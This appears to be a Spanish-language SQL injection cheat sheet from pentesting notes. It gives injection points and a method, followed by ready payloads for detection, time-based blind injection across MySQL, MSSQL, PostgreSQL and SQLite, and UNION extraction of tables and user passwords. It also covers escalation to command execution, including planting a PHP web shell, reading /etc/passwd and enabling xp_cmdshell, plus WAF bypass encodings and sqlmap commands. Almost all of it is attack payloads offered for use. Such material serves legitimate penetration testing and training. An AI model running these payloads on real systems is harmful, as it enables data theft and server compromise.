## 📍 Dónde buscar

| Vector | Detalle |
|---|---|
| **Login/registro** | `' OR 1=1 --` en username/password |
| **Búsqueda/filtros** | `search=`, `sort=`, `order=`, `filter=` |
| **IDs numéricos** | `?id=1`, `?page=1`, `?category=5` |
| **Headers loggeados** | `X-Forwarded-For`, `Referer`, `User-Agent` |
| **APIs + MongoDB** | `$ne`, `$gt`, `$regex` en filtros JSON |
## 🔢 Metodología

1. **Identificar inputs** → login, búsqueda, filtros, IDs
2. **Quoting** → `'` o `"` → error SQL = confirma tipo de BD
3. **OR bypass** → `' OR 1=1 --`
4. **UNION extraction** → `' UNION SELECT null,null,null --` (incrementa hasta sin error)
5. **Blind (boolean)** → `' AND 1=1 --` vs `' AND 1=2 --` → compara respuestas
6. **Blind (time)** → `' AND SLEEP(5) --` → delay = confirma inyección

> [!tip] Regla rápida
> Error visible → **UNION-based**. Sin error pero cambia respuesta → **Boolean blind**. Sin cambios visibles → **Time-based**.



> [!tip]- 🔍 Detección | `Payloads iniciales para confirmar inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> "                                                /* Doble comilla */
> ' OR 1=1-- -                                     /* Comentario MySQL */
> ID=2-1                                           /* Test numérico - isomorphic */
> q=Big%%                                          /* Test LIKE - doble % */
> name=Big' '                                      /* Test string - concatenación */
> ```

> [!tip]- ⏱ Time-Based Blind - MySQL | `Técnicas de sleep y benchmark para MySQL`
> ```sql
> ' AND SLEEP(5)-- -                               /* SLEEP básico */
> ') AND SLEEP(5)-- -                              /* SLEEP con paréntesis */
> " AND SLEEP(5)-- -                               /* SLEEP doble comilla */
> ' AND (SELECT SLEEP(5))-- -                      /* SELECT SLEEP */
> ' OR SLEEP(5)-- -                                /* OR SLEEP */
> ' AND BENCHMARK(10000000,SHA1('test'))-- -       /* BENCHMARK */
> ```

> [!tip]- ⏱ Time-Based Blind - MSSQL y PostgreSQL | `Técnicas de delay para MSSQL, PostgreSQL y SQLite`
> ```sql
> '; WAITFOR DELAY '0:0:5'-- -                     /* MSSQL WAITFOR */
> '); WAITFOR DELAY '0:0:5'-- -                    /* MSSQL con paréntesis */
> '; SELECT pg_sleep(5)-- -                        /* PostgreSQL pg_sleep */
> ' || pg_sleep(5)-- -                             /* PostgreSQL OR con pipes */
> ' AND 1=RANDOMBLOB(500000000)-- -                /* SQLite RANDOMBLOB */
> ```

> [!tip]- 🔗 Union-Based Extraction | `Determinar columnas y extraer datos con UNION SELECT`
> ```sql
> ' ORDER BY 1-- -                                 /* Determinar columnas incremental */
> ' UNION SELECT NULL,NULL,NULL-- -                /* UNION SELECT NULL */
> ' UNION SELECT @@version,NULL,NULL-- -           /* Extraer versión MySQL */
> ' UNION SELECT table_name,NULL FROM information_schema.tables-- -  /* Listar tablas */
> ' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -  /* Listar columnas */
> UNION SELECT CONCAT(user, CHAR(32), password) FROM users-- -  /* Sin comillas con CHAR() */
> ```

> [!tip]- ⚡ Escalación a RCE | `Ejecución de comandos y escritura de webshell en cada motor`
> ```sql
> ' UNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php'-- -  /* MySQL - webshell */
> ' UNION SELECT LOAD_FILE('/etc/passwd')-- -                    /* MySQL - leer archivos */
> '; EXEC xp_cmdshell 'whoami'-- -                               /* MSSQL - xp_cmdshell */
> '; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;-- -  /* MSSQL - habilitar xp_cmdshell */
> '; COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/html/shell.php'-- -  /* PostgreSQL - COPY TO webshell */
> '; CREATE TABLE cmd_exec(cmd_output text); COPY cmd_exec FROM PROGRAM 'whoami';-- -  /* PostgreSQL - COPY PROGRAM */
> ```

> [!tip]- 🛡️ Bypass de WAF | `Técnicas para evadir filtros de espacios, comillas, UNION, keywords y comentarios`
> 
> | WAF | Técnica | Payload |
> |-----|---------|---------|
> | Filtro de espacios | Comentarios inline | `'/**/UNION/**/SELECT/**/NULL,NULL,NULL-- -` |
> | Filtro de comillas | CHAR() encoding | `UNION SELECT CONCAT(CHAR(97),CHAR(100),CHAR(109)),NULL,NULL-- -` |
> | Filtro de UNION | Case manipulation | `' uNiOn SeLeCt NULL,NULL,NULL-- -` |
> | Filtro de keywords | Double URL encoding | `%252f%252a*/UNION%252f%252a*/SELECT%252f%252a*/NULL,NULL,NULL%252f%252a*/-- -` |
> | Filtro de comentarios | Newline bypass | `' OR 1=1%0AUNION%0ASELECT%0ANULL,NULL,NULL-- -` |

> [!tip]- 🛠️ Herramientas | `Herramientas automatizadas para detección y explotación de SQLi`
> ```sql
> sqlmap -r request.txt --batch --level=5 --risk=3 --dbs  /* sqlmap - detección y explotación */
> ghauri -r request.txt --batch --dbs                     /* ghauri - blind SQLi detection */
> Burp Suite > Extensions > SQLiPy / Hackvertor           /* Burp Suite + extensión SQLi */
> ```

